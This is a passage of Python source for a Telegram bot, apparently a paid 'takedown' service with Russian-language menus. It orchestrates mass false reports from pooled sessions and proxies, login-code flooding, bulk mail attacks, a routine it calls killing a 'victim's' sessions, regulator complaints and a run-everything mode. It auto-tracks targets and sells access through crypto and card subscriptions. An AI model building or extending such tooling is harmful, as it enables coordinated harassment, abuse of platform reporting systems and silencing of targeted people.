    code = cb.data.split(":", 1)[1]
    if code == "back":
        await state.update_data(reg_country=None)
        await ui_edit(cb.message, _cx(reg_country_card()), kb_reg_countries())
        await cb.answer()
        return
    if code not in REGULATORS:
        await cb.answer("\u274c", show_alert=True)
        return
    country = reg_country_of(code)
    await state.update_data(method="reg", reg_country=country)
    await ui_edit(cb.message, _cx(reg_reason_card(country)),
                  kb_reg_reasons_country(country))
    await cb.answer()


@router.callback_query(Report.reason, F.data.startswith("reason:"))
async def got_reason(cb: CallbackQuery, state: FSMContext):
    key = cb.data.split(":", 1)[1]
    _d0 = await state.get_data()
    if _d0.get("method") == "account":
        key = "drugs"
    if not (_d0.get("method") == "channel" and key in CHANNEL_REASONS):
        if key not in REASONS:
            await cb.answer("\u274c", show_alert=True)
            return
    _reg_code = ""
    if _d0.get("method") == "reg":
        if key not in reg_reason_keys(_d0.get("reg_country") or ""):
            await cb.answer("\u274c", show_alert=True)
            return
    if str(_d0.get("method") or "").startswith("reg_"):
        _reg_code = str(_d0["method"])[4:]
        if key not in (REGULATORS.get(_reg_code) or {}).get("reasons", {}):
            await cb.answer("\u274c", show_alert=True)
            return
    await state.update_data(reason=key)
    data = await state.get_data()
    m = METHODS.get(data["method"]) or METHODS["reg"]
    r = reason_meta(key)
    if data.get("method") == "reg":
        chain = reg_chain(key, data.get("reg_country") or "")
        await state.update_data(method=f"reg_{chain[0]}", reg_chain=chain)
        await ui_edit(cb.message, _cx(reg_route_card(key, chain)))
        await state.set_state(Report.target)
        await cb.answer()
        return
    await ui_edit(cb.message, _cx((
            bq(f"<b>{NAME}</b>")
            + f"\n\n{r['e']} <b>{r['l']}</b>\n\n"
            + f"\U0001f50d {m['hint']}"
        )), InlineKeyboardMarkup(inline_keyboard=[
            [_btn(text="⬅️ \u041d\u0430\u0437\u0430\u0434", callback_data="back:reasons")],
        ]))
    await state.set_state(Report.target)
    await cb.answer()


@router.callback_query(F.data == "back:reasons")
async def back_reasons(cb: CallbackQuery, state: FSMContext):
    data = await state.get_data()
    method = str(data.get("method") or "")
    m = METHODS.get(method, METHODS["message"])
    if method == "reg" or method.startswith("reg_"):
        country = data.get("reg_country") or ""
        if not country and method.startswith("reg_"):
            country = reg_country_of(method[4:])
        if country:
            await state.update_data(method="reg", reg_country=country)
            await ui_edit(cb.message, _cx(reg_reason_card(country)),
                          kb_reg_reasons_country(country))
        else:
            await ui_edit(cb.message, _cx(reg_country_card()),
                          kb_reg_countries())
        await state.set_state(Report.reason)
        await cb.answer()
        return
    await ui_edit(cb.message, _cx((
            bq(f"<b>{NAME}</b>")
            + f"\n\n{m['e']} <b>{m['l']}</b>\n\n"
            + "\u26a0\ufe0f \u0412\u044b\u0431\u0435\u0440\u0438\u0442\u0435 \u043f\u0440\u0438\u0447\u0438\u043d\u0443 \u0436\u0430\u043b\u043e\u0431\u044b:"
        )), kb_reasons(method))
    await state.set_state(Report.reason)
    await cb.answer()


@router.callback_query(Report.comment, F.data == "skip_comment")
async def skip_comment(cb: CallbackQuery, state: FSMContext):
    await state.update_data(comment="")
    data = await state.get_data()
    await safe_edit(cb.message,
        summary_text(data), parse_mode=ParseMode.HTML, reply_markup=kb_confirm())
    await state.set_state(Report.confirm)
    await cb.answer()


@router.message(Report.comment)
async def got_comment(msg: Message, state: FSMContext):
    data0 = await state.get_data()
    if data0.get("method") == "reg":
        txt = (msg.text or "").strip()[:3800]
        if len(txt) < 20:
            await msg.answer(_cx(
                "❌ Слишком коротко — пришли текст жалобы одним сообщением."),
                parse_mode=ParseMode.HTML)
            return
        rk = data0.get("reason") or "other"
        chain = data0.get("reg_chain") or reg_candidates(rk) or ["de"]
        await state.update_data(comment=txt, method=f"reg_{chain[0]}",
                                reg_chain=chain)
        data = await state.get_data()
        await msg.answer(_cx(summary_text(data)), parse_mode=ParseMode.HTML,
                         reply_markup=kb_confirm())
        await state.set_state(Report.confirm)
        return
    await state.update_data(comment=(msg.text or "").strip()[:3800])
    data = await state.get_data()
    await msg.answer(_cx(
        summary_text(data)), parse_mode=ParseMode.HTML, reply_markup=kb_confirm())
    await state.set_state(Report.confirm)


@router.callback_query(Report.comment, F.data == "cmt:custom")
async def cmt_custom(cb: CallbackQuery, state: FSMContext):
    await safe_edit(cb.message, _cx(
        bq(f"<b>{NAME}</b>  —  Свой текст")
        + "\n\n✍️ Пришли текст жалобы одним сообщением — он уйдёт "
        "в каждую жалобу как есть."),
        parse_mode=ParseMode.HTML,
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [_btn(text="⬅️ Назад", callback_data="cmt:menu")],
        ]))
    await cb.answer()


@router.callback_query(Report.comment, F.data == "bot:tpl")
async def bot_template(cb: CallbackQuery, state: FSMContext):
    """Bot method: keep the reason's template instead of writing own text."""
    data = await state.get_data()
    rk = data.get("reason") or "personal"
    tpl = bot_reason_text(rk)
    await state.update_data(comment=tpl, variants=[tpl])
    data = await state.get_data()
    await safe_edit(cb.message, _cx(summary_text(data)),
                    parse_mode=ParseMode.HTML, reply_markup=kb_confirm())
    await state.set_state(Report.confirm)
    await cb.answer()


@router.callback_query(Report.comment, F.data == "cmt:auto")
async def cmt_auto(cb: CallbackQuery, state: FSMContext):
    data = await state.get_data()
    _fixed = METHOD_TEXT_OVERRIDES.get((data.get("method"), data.get("reason")))
    await state.update_data(comment=_fixed or "")
    data = await state.get_data()
    await safe_edit(cb.message, _cx(summary_text(data)),
                    parse_mode=ParseMode.HTML, reply_markup=kb_confirm())
    await state.set_state(Report.confirm)
    await cb.answer()


@router.callback_query(Report.comment, F.data == "cmt:menu")
async def cmt_menu(cb: CallbackQuery, state: FSMContext):
    data = await state.get_data()
    await safe_edit(cb.message, _cx(comment_step_text(data)),
                    parse_mode=ParseMode.HTML, reply_markup=kb_comment_step())
    await cb.answer()


@router.callback_query(Report.comment, F.data == "cmt:back")
async def cmt_back(cb: CallbackQuery, state: FSMContext):
    data = await state.get_data()
    m = METHODS.get(data.get("method", "message"), METHODS["message"])
    await safe_edit(cb.message, _cx(
        bq(f"<b>{NAME}</b>")
        + f"\n\n{m['e']} <b>{m['l']}</b>"
        + "\n\n⚠️ Выберите причину жалобы:"),
        parse_mode=ParseMode.HTML, reply_markup=kb_reasons(data.get("method") or ""))
    await state.set_state(Report.reason)
    await cb.answer()


@router.callback_query(Report.confirm, F.data.startswith("confirm:"))
async def got_confirm(cb: CallbackQuery, state: FSMContext):
    action = cb.data.split(":", 1)[1]
    if action != "yes":
        caption = hero_caption(cb.from_user.id)
        try:
            await cb.message.delete()
        except Exception:
            pass
        await send_hero(
            cb.message,
            caption=_cx(caption),
            parse_mode=ParseMode.HTML,
            reply_markup=kb_main(cb.from_user.id),
        )
        await state.clear()
        await cb.answer()
        return

    await cb.answer()   # ack before slow GitHub reads
    data = await state.get_data()
    if data.get("method") not in METHODS:
        await cb.message.answer("Метод больше недоступен — /start")
        await state.clear()
        return
    t = data["target"]
    _block = await report_gate_block(cb.from_user.id, data.get("method", ""))
    if _block:
        await cb.message.answer(_block, parse_mode=ParseMode.HTML)
        return
    r = reason_meta(data.get("reason") or "spam")
    m = METHODS.get(data["method"]) or METHODS["reg"]
    c = data.get("comment", "")   # empty = per-session unique templates downstream
    variants = data.get("variants")
    ts = datetime.now().strftime("%H:%M:%S")

    if cb.from_user:
        set_current_user(f"{cb.from_user.full_name} ( id {cb.from_user.id} )")

    is_web = data["method"] == "web"
    # what actually goes out when the admin skipped the comment step —
    # resolved here so the pool log shows the real payload, not "нет"
    c_display = c
    if not c_display:
        if data["method"] == "code":
            c_display = "\u043a\u043e\u0434\u044b \u0432\u0445\u043e\u0434\u0430 (\u0431\u0435\u0437 \u0442\u0435\u043a\u0441\u0442\u0430 \u0436\u0430\u043b\u043e\u0431\u044b)"
        else:
            c_display = pick_comment(data["reason"], data["method"])
    if data["method"] == "account":
        c_display = PROFILE_REPORT_TEXT
    if is_web:
        unit_name = "\u0437\u0430\u044f\u0432\u043e\u043a"
    elif str(data["method"]).startswith("reg_"):
        unit_name = "\u0437\u0430\u044f\u0432\u043e\u043a"
    elif data["method"] == "mail":
        unit_name = "\u043f\u0438\u0441\u0435\u043c"
    else:
        unit_name = "\u0437\u0430\u043f\u0443\u0441\u043a\u043e\u0432"
    tgt_raw = t["raw"]
    esc_raw = html_mod.escape(tgt_raw)

    # ── protect gate: every method ──
    probe_note = ""
    hit = is_target_whitelisted(tgt_raw)
    if hit:
        await cb.message.answer("⛔️ Цель в протект-листе!")
        await push_send_log(
            "Попытка снести цель из протект-листа",
            [f"\U0001f3af <code>{esc_raw}</code> (паттерн: <code>{html_mod.escape(hit)}</code>)",
             f"\U0001f464 {html_mod.escape(cb.from_user.full_name)} "
             f"(<code>{cb.from_user.id}</code>) | метод: "
             f"{html_mod.escape(str(data['method']))}"])
        await state.clear()
        return
    if data["method"] == "bot":
        try:
            await cb.message.edit_caption(
                caption=_cx((bq(f"<b>{NAME}</b>  \u00b7  \U0001f916 \u041f\u0440\u043e\u0431\u0430 \u0446\u0435\u043b\u0438")
                         + "\n\n\u23f3 \u041e\u0434\u043d\u0430 \u0441\u0435\u0441\u0441\u0438\u044f \u043f\u0438\u0448\u0435\u0442 \u0431\u043e\u0442\u0443 /start...")),
                parse_mode=ParseMode.HTML)
        except Exception:
            pass
        try:
            pr = await asyncio.wait_for(bot_probe_target(tgt_raw), timeout=25)
        except asyncio.TimeoutError:
            pr = {"found": True, "ok": False,
                  "error": "проба не ответила за 25 с — запускаю без неё"}
        if not pr.get("found") and pr.get("error"):
            await cb.message.answer(
                "⚠️ Цель не отвечает: " + pr["error"][:120])
            await state.clear()
            return
        if pr.get("ok"):
            probe_note = ("\n\U0001f916 <b>\u041f\u0440\u043e\u0431\u0430:</b> "
                          + ("\u26a1 \u043a\u0430\u043f\u0447\u0430-\u0431\u043e\u0442 (\u041a\u0414 5 \u043c\u0438\u043d)"
                             if pr.get("captcha") else "\u2705 \u043e\u0442\u0432\u0435\u0447\u0430\u0435\u0442")
                          + (f" | <i>{html_mod.escape(pr.get('preview', '')[:90])}</i>"
                             if pr.get("preview") else ""))
        else:
            probe_note = ("\n\U0001f916 <b>\u041f\u0440\u043e\u0431\u0430:</b> \u26a0\ufe0f "
                          + html_mod.escape(pr.get("error", "\u043d\u0435\u0434\u043e\u0441\u0442\u0443\u043f\u0435\u043d")))
        try:
            await cb.message.edit_caption(
                caption=_cx((bq(f"<b>{NAME}</b>  \u00b7  \U0001f916 \u041f\u0440\u043e\u0431\u0430 \u0446\u0435\u043b\u0438")
                         + "\n\n" + probe_note.lstrip("\n"))),
                parse_mode=ParseMode.HTML)
        except Exception:
            pass

    # auto-watch every complained entity — no manual target selection needed
    if (data["method"] not in ("code", "mail", "telegraph", "session")
            and not str(data["method"]).startswith("reg_")):
        try:
            _watch_add(cb.from_user.id, tgt_raw)
        except Exception as _wa_err:
            log.warning("auto-watch add failed: %s", _wa_err)

    if data["method"] == "code":
        report_task = track_report(data["method"], code_flood(t["entity"]),
                                   target=tgt_raw)
    elif data["method"] == "mail":
        report_task = track_report(data["method"], mail_bulk_send(
            tgt_raw, data["reason"]), target=tgt_raw)
    elif is_web:
        report_task = track_report(data["method"],
            fire_web_reports(tgt_raw, r["l"], c, data["reason"]),
            target=tgt_raw)
    elif str(data["method"]).startswith("reg_"):
        _chain = [x for x in (data.get("reg_chain") or []) if x in REGULATORS]
        report_task = track_report(data["method"],
            fire_regulator_best(data.get("reason") or "other", tgt_raw, c, _chain),
            target=tgt_raw)
    elif data["method"] == "channel":
        report_task = track_report(data["method"],
            fire_channel_reports(t["entity"], data["reason"], c,
                                 t.get("msg_id"), variants),
            target=t["entity"])
    elif data["method"] == "message":
        if not t.get("msg_id"):
            await cb.message.answer("Нужна ссылка на сообщение")
            await state.clear()
            return
        report_task = track_report(data["method"],
            fire_message_reports(t["entity"], c, t["msg_id"], variants,
                                 (data.get("reason") or "")),
            target=t["entity"])
    elif data["method"] == "session":
        report_task = track_report(data["method"],
            fire_session_snos(t["entity"], t.get("phone", ""),
                              cb.from_user.id if cb.from_user else 0),
            target=t["entity"])
    elif data["method"] == "telegraph":
        report_task = track_report(data["method"],
            fire_telegraph_snos(tgt_raw, c), target=tgt_raw)
    elif data["method"] == "dsa":
        from dsa_http import dsa_report
        report_task = track_report(
            data["method"],
            dsa_report(tgt_raw, data.get("reason") or "other", c,
                       t.get("msg_id")),
            target=tgt_raw)
    elif data["method"] == "account":
        report_task = track_report(data["method"],
            fire_account_strike(
                t["entity"], c,
                reason_key=data.get("reason", "spam")),
            target=t["entity"])
    elif data["method"] == "combined":
        report_task = track_report(data["method"],
            fire_combined(
                t["entity"], c,
                reason_key=data.get("reason", "spam"),
                msg_id=t.get("msg_id"),
                variants=variants),
            target=t["entity"])
    elif data["method"] == "auto":
        report_task = track_report(data["method"],
            fire_auto(
                t["entity"], c,
                reason_key=data.get("reason", "spam"),
                variants=variants,
                msg_id=t.get("msg_id")),
            target=t["entity"])
    elif data["method"] == "universal":
        report_task = track_report(data["method"],
            fire_universal(
                tgt_raw, t["entity"],
                data.get("reason") or "spam", c,
                msg_id=t.get("msg_id"), variants=variants),
            target=tgt_raw)
    else:
        report_task = track_report(data["method"],
            fire_reports(t["entity"], data["reason"], c,
                         t.get("msg_id"), data["method"], variants),
            target=t["entity"])

    if report_task is None:
        await cb.message.answer(
            _cx(method_busy_wait_text(data["method"])),
            parse_mode=ParseMode.HTML,
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                [_btn(text="🔁 Повторить",
                                      callback_data="confirm:yes")]
            ]))
        return

    # ── loading animation while workers run ──
    is_code = data["method"] == "code"
    act_label = ("\u041e\u0442\u043f\u0440\u0430\u0432\u043a\u0430 \u043a\u043e\u0434\u043e\u0432 \u0432\u0445\u043e\u0434\u0430..."
                 if is_code else
                 "\u041e\u0442\u043f\u0440\u0430\u0432\u043a\u0430 \u043F\u0438\u0441\u0435\u043C..."
                 if data["method"] == "mail" else
                 "Снос сессий жертвы..."
                 if data["method"] == "session" else
                 "Отправка писем..."
                 if data["method"] == "telegraph" else
                 "Отправка в регулятор..."
                 if str(data["method"]).startswith("reg_") else
                 "Запуск всех методов..."
                 if data["method"] == "universal" else
                 "\u041e\u0442\u043f\u0440\u0430\u0432\u043a\u0430 \u0436\u0430\u043b\u043e\u0431\u044b...")
    sp_frames = "\u280b\u2819\u2839\u2838\u283c\u2834\u2826\u2827\u2807\u280f"
    started = asyncio.get_event_loop().time()
    i = 0
    while not report_task.done():
        frame = sp_frames[i % len(sp_frames)]
        elapsed = int(asyncio.get_event_loop().time() - started)
        if elapsed > method_cap(data["method"]):
            log.error("report screen hit the cap for %s", data["method"])
            report_task.cancel()
            break
        anim = (
            bq(f"<b>{NAME}</b>  \u2014  \u041e\u0442\u043f\u0440\u0430\u0432\u043a\u0430")
            + "\n\n"
            + f"<b>{frame}</b> {act_label}\n\n"
            + f"\U0001f3af {report_target_html(tgt_raw, t.get('msg_id'), tgt_raw)}\n"
            + ("" if is_code else f"\u26a0\ufe0f {r['e']} {r['l']}\n")
            + f"\u23f1 {elapsed}s"
        )
        try:
            await safe_edit(cb.message, anim, parse_mode=ParseMode.HTML,
                            reply_markup=InlineKeyboardMarkup(inline_keyboard=[]))
        except Exception:
            pass
        i += 1
        await asyncio.sleep(1.0)

    try:
        res = await report_task
    except asyncio.CancelledError:
        log.error("report task cancelled by the wall clock")
        res = {"ok": 0, "fail": 1, "total": 1,
               "details": [{"name": "worker", "proxy": "-", "ok": False,
                            "err": f"остановлено по таймауту "
                                   f"{method_cap(data['method'])} с"}]}
    except Exception as e:
        log.error("report task crashed: %s", e)
        res = {"ok": 0, "fail": 1, "total": 1,
               "details": [{"name": "worker", "proxy": "-",
                            "ok": False, "err": str(e)}]}
    res.setdefault("details", [])
    ok = int(res.get("ok") or res.get("sent") or 0)
    total = int(res.get("total") or 1)
    skip = int(res.get("skip") or 0)
    skip_left = int(res.get("skip_left") or 0)

    # ── write log txt (always: a failed send needs the log even more) ──
    LOGS_DIR.mkdir(exist_ok=True)
    stamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    log_path = LOGS_DIR / f"report_{stamp}.txt"
    dash = "\u2014"
    log_lines = [
        f"Arch V3 \u2014 \u0436\u0443\u0440\u043d\u0430\u043b \u043e\u0442\u043f\u0440\u0430\u0432\u043a\u0438",
        f"\u0414\u0430\u0442\u0430: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}",
        f"\u041c\u0435\u0442\u043e\u0434: {m['l']}",
        f"\u0426\u0435\u043b\u044c: {tgt_raw}",
        f"\u041f\u0440\u0438\u0447\u0438\u043d\u0430: {r['l']}",
        f"\u041a\u043e\u043c\u043c\u0435\u043d\u0442\u0430\u0440\u0438\u0439: {c or dash}",
        f"\u041e\u0442: {cb.from_user.full_name} (id {cb.from_user.id})",
        f"\u0418\u0442\u043e\u0433: {ok}/{total} {unit_name} \u0443\u0441\u043f\u0435\u0448\u043d\u043e",
        "",
        "\u2500\u2500\u2500 \u0434\u0435\u0442\u0430\u043b\u0438 \u2500\u2500\u2500",
    ]
    for d in res["details"]:
        mark = "\u2705" if d.get("ok") else "\u274c"
        line = f"{mark} {d.get('name', '?')} | {d.get('proxy') or '-'}"
        if not d.get("ok") and d.get("err"):
            line += f" | {d['err']}"
        log_lines.append(line)
    if data["method"] in ("code", "mail"):
        log_lines = [ln for ln in log_lines
                     if not (ln.startswith("\u041f\u0440\u0438\u0447\u0438\u043d\u0430:")
                             or ln.startswith("\u041a\u043e\u043c\u043c\u0435\u043d\u0442\u0430\u0440\u0438\u0439:"))]
    # Mail goes to 24 inboxes: a file with hundreds of rows is noise, and
    # the two counters on the final screen are the whole report.
    if data["method"] == "mail":
        log_path = None
    else:
        try:
            log_path.write_text("\n".join(log_lines), encoding="utf-8",
                                errors="replace")
        except Exception as e:
            log.warning("report log write failed: %s", e)

    if ok <= 0 and skip:
        # every live session already reported this target. Telegram ignores
        # the duplicate for ~24h, so say that instead of "all sessions failed".
        try:
            await safe_edit(cb.message, _cx(
                bq(f"<b>{NAME}</b>  —  ⏭ Уже жаловались")
                + f"\n\n🎯 {report_target_html(tgt_raw, t.get('msg_id'), tgt_raw)}"
                + "\n\nС этих аккаунтов жалоба на эту цель уже уходила. "
                  "Повтор Telegram проигнорирует — это не отказ, а "
                  "ограничение на повторные сигналы."
                + f"\n\n⏳ Ждать: <b>{_wait_human(skip_left)}</b>"
                + f"\n⏭ Пропущено сессий: <b>{skip}</b>"
                + f"\n🕒 {ts}"),
                parse_mode=ParseMode.HTML,
                reply_markup=kb_main(cb.from_user.id))
        except Exception as e:
            log.warning("dedup screen edit failed: %s", e)
        await state.clear()
        return
    if ok <= 0:
        errs = [str(d.get("err") or "") for d in res["details"]
                if not d.get("ok") and d.get("err")]
        why = html_mod.escape(
            (errs[0] if errs else pool_status_line())[:400])
        try:
            _watch_remove_one(cb.from_user.id, tgt_raw)
        except Exception:
            pass
        try:
            await safe_edit(cb.message, _cx(
                bq(f"<b>{NAME}</b>  —  ❌ Не отправлено")
                + "\n\n⚠️ <b>Причина:</b> <code>" + why + "</code>"
                + f"\n\U0001f3af {report_target_html(tgt_raw, t.get('msg_id'), tgt_raw)}"
                + (f"\n\n\U0001f7e2 Успешно: {ok}\n"
                   f"\U0001f534 Ошибки: {max(total - ok, 0)}"
                   if data["method"] == "mail" else
                   "\n\nНи одна сессия не прошла — попробуй другой метод "
                   "или повтори позже.")),
                parse_mode=ParseMode.HTML,
                reply_markup=kb_main(cb.from_user.id))
        except Exception as e:
            log.warning("fail screen edit failed: %s", e)
        await send_log_file(cb.bot, log_path, "📄 Лог отправки",
                            cb.from_user.id, kb_main(cb.from_user.id))
        await state.clear()
        return
    if data["method"] == "message":
        try:
            sender = await resolve_message_sender(t["entity"], t.get("msg_id"))
            if sender and _watch_add_sender(cb.from_user.id, sender, tgt_raw):
                log.info("watch: sender %s tracked for %s", sender, tgt_raw)
        except Exception as e:
            log.warning("sender watch setup failed: %s", e)
    # ── final screen ──
    head = ("\u2705 <b>\u041a\u043e\u0434\u044b \u043e\u0442\u043f\u0440\u0430\u0432\u043b\u0435\u043d\u044b</b>"
            if is_code else
            "\u2705 <b>\u041f\u0438\u0441\u044C\u043C\u0430 \u043E\u0442\u043F\u0440\u0430\u0432\u043B\u0435\u043D\u044B</b>"
            if data["method"] == "mail" else
            "\u2705 <b>\u0421\u043d\u043e\u0441 \u0441\u0435\u0441\u0441\u0438\u0439 \u0437\u0430\u043f\u0443\u0449\u0435\u043d</b>"
            if data["method"] == "session" else
            "\u2705 <b>\u041f\u0438\u0441\u044c\u043c\u0430 \u043e\u0442\u043f\u0440\u0430\u0432\u043b\u0435\u043d\u044b</b>"
            if data["method"] == "telegraph" else
            "\u2705 <b>\u0423\u0441\u043f\u0435\u0448\u043d\u043e 1/1</b>"
            if data["method"] == "dsa" else
            "✅ <b>Универсальный отработал</b>"
            if data["method"] == "universal" else
            "\u2705 <b>\u0416\u0430\u043b\u043e\u0431\u0430 \u043e\u0442\u043f\u0440\u0430\u0432\u043B\u0435\u043d\u0430</b>")
    text = (
        bq(f"<b>{NAME}</b>  \u2014  \u0413\u043e\u0442\u043e\u0432\u043e")
        + "\n\n"
        + head + "\n\n"
        + f"\U0001f3af {report_target_html(tgt_raw, t.get('msg_id'), tgt_raw)}\n"
        + ("" if is_code else f"\u26a0\ufe0f {r['e']} {r['l']}\n")
        + (f"⏭ Пропущено (уже жаловались): {skip}\n" if skip else "")
        + (("\n".join(
            f"{'✅' if m['ok'] else '❌'} {m['name']}: {m['ok']}/{m['total']}"
            for m in (res.get("methods") or [])) + "\n")
           if data["method"] == "universal" else "")
        + (f"\U0001f7e2 \u0423\u0441\u043f\u0435\u0448\u043d\u043e: {ok}\n"
           f"\U0001f534 \u041e\u0448\u0438\u0431\u043a\u0438: {max(total - ok, 0)}\n"
           if data["method"] == "mail" else
           f"\u26a1 \u0412\u044b\u043f\u043e\u043b\u043d\u0435\u043d\u043e \u0443\u0441\u043f\u0435\u0448\u043d\u043e\n")
        + f"\U0001f552 {ts}"
    )
    try:
        await cb.message.delete()
    except Exception:
        pass
    try:
        await send_hero(
            cb.message,
            caption=_cx(text),
            parse_mode=ParseMode.HTML,
            reply_markup=kb_main(cb.from_user.id),
        )
    except Exception as e:
        log.warning("hero gif failed: %s", e)
        try:
            await cb.message.answer(_cx(text), parse_mode=ParseMode.HTML,
                                    reply_markup=kb_main(cb.from_user.id))
        except Exception:
            pass

    await send_log_file(
        cb.bot, log_path,
        "\U0001f4c4 \u041b\u043e\u0433 \u043e\u0442\u043f\u0440\u0430\u0432\u043a\u0438",
        cb.from_user.id, kb_main(cb.from_user.id))

    if POOL_CHAT_ID:
        comment_text = c_display if c_display else "\u043d\u0435\u0442"
        me = m["e"]
        ml = m["l"]
        re_ = r["e"]
        rl = r["l"]
        traw = t["raw"]
        uname = cb.from_user.full_name
        uid = cb.from_user.id
        pool_head = ("\u041a\u043e\u0434-\u0444\u043B\u0443\u0434"
                     if is_code else
                     "Mail-\u0430\u0442\u0430\u043A\u0430"
                     if data["method"] == "mail" else
                     "Снос сессий"
                     if data["method"] == "session" else
                     "Telegraph"
                     if data["method"] == "telegraph" else
                     "\u041d\u043e\u0432\u0430\u044F \u0436\u0430\u043B\u043E\u0431\u0430")
        pool_text = (
            bq(f"<b>{NAME}</b>  \u2014  {pool_head}")
            + f"\n\n\U0001f464 <b>\u041e\u0442:</b> {uname} (<code>{uid}</code>)"
            + f"\n{me} <b>\u041c\u0435\u0442\u043e\u0434:</b> {ml}"
            + f"\n\U0001f3af <b>\u0426\u0435\u043b\u044c:</b> "
              + report_target_html(traw, t.get("msg_id"), traw)
            + ("" if is_code else
               f"\n\u26a0\ufe0f <b>\u041f\u0440\u0438\u0447\u0438\u043d\u0430:</b> {re_} {rl}"
               + f"\n\U0001f4ac <b>\u041a\u043e\u043c\u043c\u0435\u043d\u0442:</b> {comment_text}")
            + (probe_note.replace("\n", "", 1) if probe_note else "")
            + f"\n\U0001f4e6 {ok}/{total}"
            + f"\n\U0001f552 {ts}"
        )
        try:
            await send_main(int(POOL_CHAT_ID), pool_text, parse_mode=ParseMode.HTML)
        except Exception as e:
            log.warning("pool send failed: %s", e)

    log.info("report: %s | %s | %d/%d", t["raw"], data["reason"], res["ok"], res["total"])
    await state.clear()


# ── subscriptions (xRocket Pay) ─────────────────────────
SUBS_FILE = Path(__file__).parent / "subs.json"
XROCKET_API = "https://pay.api.xrocket.exchange/api/v1"
XROCKET_CURRENCY = "USDT"

SUB_PLANS = {
    "d1":   {"label": "1 \u0434\u0435\u043d\u044c",     "days": 1,   "price": 0.75},
    "d7":   {"label": "7 \u0434\u043d\u0435\u0439",     "days": 7,   "price": 2.25},
    "d30":  {"label": "30 \u0434\u043d\u0435\u0439",    "days": 30,  "price": 5.25},
    "d90":  {"label": "90 \u0434\u043d\u0435\u0439",    "days": 90,  "price": 9.75},
    "prem": {"label": "\u041f\u0440\u0435\u043c\u0438\u0443\u043c \u043d\u0430\u0432\u0441\u0435\u0433\u0434\u0430", "days": None, "price": 2.25},
}

# tariff buttons: one glyph per term, not the same money bag on every row
PLAN_EMOJI = {
    "d1": "\u26a1", "d7": "\U0001f5d3\ufe0f",
    "d30": "\U0001f4c5", "d90": "\U0001f4c6",
    "prem": "\U0001f451",
}

# subscription renewal nudge: one DM a day before expiry, with the same
# XTR invoice links the tariff menu uses (stars land on @ArchV3Bot)
SUB_REMIND_WINDOW = int(os.getenv("SUB_REMIND_WINDOW") or str(24 * 3600))
SUB_REMIND_STEP = int(os.getenv("SUB_REMIND_STEP") or "1800")
_MSK = timezone(timedelta(hours=3))


def _msk_day(offset: int = 0) -> str:
    return datetime.fromtimestamp(time.time() + offset * 86400,
                                  _MSK).strftime("%Y-%m-%d")

# ── Cloudtips (RU cards / SBP) ───────────────────────────
CLOUDTIPS_PAGE = "https://pay.cloudtips.ru/p/a5139821"
CLOUDTIPS_RATE = float(os.getenv("CLOUDTIPS_RATE", "100"))   # rub per USDT
CT_PENDING_FILE = Path(__file__).parent / "ct_pending.json"


def ct_price_rub(pk: str) -> float:
    return round(SUB_PLANS[pk]["price"] * CLOUDTIPS_RATE, 2)


def ct_amount(uid: int, pk: str) -> str:
    """Price with unique kopeck tail (10..99) derived from user id."""
    tail = 10 + uid % 90
    return f"{SUB_PLANS[pk]['price'] * CLOUDTIPS_RATE + tail / 100:.2f}"


def load_ct_pending() -> dict:
    try:
        return json.loads(CT_PENDING_FILE.read_text(encoding="utf-8"))
    except Exception:
        return {}


def save_ct_pending(d: dict) -> None:
    CT_PENDING_FILE.write_text(json.dumps(d, ensure_ascii=False),
                               encoding="utf-8")


CT_OIDC = "https://identity.cloudtips.ru/connect/token"
CT_API = "https://api.cloudtips.ru/api"
CT_SESSION_FILE = Path(__file__).parent / "ct_session.json"
_ct_tok = {"access": "", "exp": 0.0}
_ct_refresh_broken = False   # invalid_grant = no point retrying every 45s
_last_balance: float | None = None


def load_ct_session() -> dict:
    try:
        return json.loads(CT_SESSION_FILE.read_text(encoding="utf-8"))
    except Exception:
        return {}


def save_ct_session(d: dict) -> None:
    CT_SESSION_FILE.write_text(json.dumps(d, ensure_ascii=False),
                               encoding="utf-8")


async def ct_refresh_access() -> str | None:
    """Receiver token via OIDC refresh grant — no captcha involved."""
    global _ct_refresh_broken
    if _ct_refresh_broken:
        return None
    sess = load_ct_session()
    rt = sess.get("refresh") or os.getenv("CLOUDTIPS_REFRESH", "").strip()
    if not rt:
        return None
    body = {"client_id": "MobilePhone", "client_type": "ReceiverWeb",
            "grant_type": "refresh_token", "refresh_token": rt}
    async with aiohttp.ClientSession() as s:
        async with s.post(CT_OIDC, data=body,
                          timeout=aiohttp.ClientTimeout(total=20)) as r:
            j = await r.json(content_type=None)
            if r.status == 200 and isinstance(j, dict) \
                    and j.get("access_token"):
                new_rt = j.get("refresh_token") or rt
                save_ct_session({"access": j["access_token"],
                                 "refresh": new_rt, "ts": time.time()})
                if new_rt != rt:
                    # rotation token is a secret — never commit it to the repo
                    log.info("cloudtips refresh token rotated (local only)")
                _ct_tok.update(access=j["access_token"],
                               exp=time.time() + 2400)
                return j["access_token"]
            if str(j.get("error") or "") == "invalid_grant":
                _ct_refresh_broken = True
                log.warning("cloudtips refresh token invalid — disabled "
                            "until CLOUDTIPS_REFRESH is replaced")
            else:
                log.error("cloudtips refresh failed: %s %s", r.status,
                          str(j)[:200])
    return None


def _ct_pick_balance(obj, depth: int = 0):
    """Best-effort numeric extraction from accumulations/summary."""
    if depth > 4 or not isinstance(obj, (dict, list)):
        return None
    prefixes = ("available", "total", "balance", "current", "accumulated",
                "amount", "sum", "free", "onbalance")
    if isinstance(obj, dict):
        for k, v in obj.items():
            if isinstance(v, (int, float)) and \
                    str(k).lower().startswith(prefixes):
                return float(v)
        for v in obj.values():
            r = _ct_pick_balance(v, depth + 1)
            if r is not None:
                return r
    else:
        for v in obj[:10]:
            r = _ct_pick_balance(v, depth + 1)
            if r is not None:
                return r
    return None


async def ct_fetch_balance() -> float | None:
    tok = _ct_tok["access"]
    if time.time() > _ct_tok["exp"]:
        tok = await ct_refresh_access()
        if not tok:
            return None
    for attempt in (1, 2):
        async with aiohttp.ClientSession() as s:
            async with s.get(f"{CT_API}/accumulations/summary",
                             headers={"Authorization": f"Bearer {tok}"},
                             timeout=aiohttp.ClientTimeout(total=20)) as r:
                j = await r.json(content_type=None)
                if r.status == 401 and attempt == 1:
                    _ct_tok["exp"] = 0
                    tok = await ct_refresh_access()
                    if not tok:
                        return None
                    continue
                if r.status != 200:
                    log.error("cloudtips summary %s: %s", r.status,
                              str(j)[:200])
                    return None
        val = _ct_pick_balance(j)
        if val is None:
